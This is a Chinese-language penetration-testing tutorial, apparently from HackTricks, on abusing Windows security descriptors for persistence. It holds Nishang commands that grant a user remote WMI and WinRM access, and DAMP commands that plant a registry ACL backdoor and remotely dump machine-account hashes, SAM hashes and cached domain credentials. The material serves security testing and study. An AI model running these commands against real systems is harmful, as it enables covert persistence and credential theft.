# <span class="translation-source-anchor" id="security-descriptors"></span>安全描述符

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="security-descriptors-1"></span>安全描述符

Windows 安全描述符包含所有者 SID、主组 SID、用于控制访问的自主访问控制列表（DACL），以及主要用于审计的系统访问控制列表（SACL）。安全描述符定义语言（SDDL）是其文本表示形式；ACE 字符串的形式为 `ace_type;ace_flags;rights;object_guid;inherit_object_guid;account_sid;`。<sup>[[1]](#references)[[4]](#references)</sup>

安全描述符存储了可保护对象的所有者，以及允许或拒绝哪些主体对其拥有特定权限。如果攻击者能够更改 DACL，就可以授予低权限主体通常需要管理角色才能拥有的权限。

因此，经过精细修改的描述符可用于持久化：该帐户仍不属于显而易见的特权组，同时保留对特定管理界面的访问权限。测试前请保留原始描述符，以便准确撤销更改。

### <span class="translation-source-anchor" id="access-to-wmi"></span>WMI 访问权限

你可以授予用户**远程执行 WMI** 的权限，[**使用此脚本**](https://github.com/samratashok/nishang/blob/master/Backdoors/Set-RemoteWMI.ps1)<sup>[[2]](#references)</sup>：

```bash
Set-RemoteWMI -UserName student1 -ComputerName dcorp-dc -Namespace 'root\cimv2' -Verbose
Set-RemoteWMI -UserName student1 -ComputerName dcorp-dc -Namespace 'root\cimv2' -Remove -Verbose # Remove
```

### <span class="translation-source-anchor" id="访问-winrm"></span><span class="translation-source-anchor" id="access-to-winrm"></span>WinRM 访问权限

使用 Nishang 的 `Set-RemotePSRemoting` 函数，授予用户访问远程 PowerShell/WinRM 终端的权限：<sup>[[2]](#references)</sup>

```bash
Set-RemotePSRemoting -UserName student1 -ComputerName <remotehost> -Verbose
Set-RemotePSRemoting -UserName student1 -ComputerName <remotehost> -Remove #Remove
```

### <span class="translation-source-anchor" id="远程访问-hashes"></span><span class="translation-source-anchor" id="remote-access-to-hashes"></span>远程访问哈希

DAMP 可以创建一个注册表 ACL 后门，之后可借此远程获取机器帐户哈希、本地 SAM 哈希和缓存的域凭据。向一个原本普通的帐户授予这些范围有限的权限——尤其是在域控制器上授予——无需加入特权组即可实现强大的持久化。<sup>[[3]](#references)</sup>

```bash
# allows for the remote retrieval of a system's machine and local account hashes, as well as its domain cached credentials.
Add-RemoteRegBackdoor -ComputerName <remotehost> -Trustee student1 -Verbose

# Abuses the ACL backdoor set by Add-RemoteRegBackdoor to remotely retrieve the local machine account hash for the specified machine.
Get-RemoteMachineAccountHash -ComputerName <remotehost> -Verbose

# Abuses the ACL backdoor set by Add-RemoteRegBackdoor to remotely retrieve the local SAM account hashes for the specified machine.
Get-RemoteLocalAccountHash -ComputerName <remotehost> -Verbose

# Abuses the ACL backdoor set by Add-RemoteRegBackdoor to remotely retrieve the domain cached credentials for the specified machine.
Get-RemoteCachedCredential -ComputerName <remotehost> -Verbose
```

查看 [**Silver Tickets**](silver-ticket.md)，了解如何使用域控制器的计算机帐户哈希值。

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [安全描述符定义语言 - Microsoft Learn](https://learn.microsoft.com/en-us/windows/win32/secauthz/security-descriptor-definition-language)
- [2] [nishang - Set-RemoteWMI.ps1](https://github.com/samratashok/nishang/blob/master/Backdoors/Set-RemoteWMI.ps1)
- [3] [DAMP - 自主访问控制列表修改项目](https://github.com/HarmJ0y/DAMP)
- [4] [Microsoft Learn — 安全描述符字符串格式](https://learn.microsoft.com/en-us/windows/win32/secauthz/security-descriptor-string-format)

{{#include ../../banners/hacktricks-training.md}}
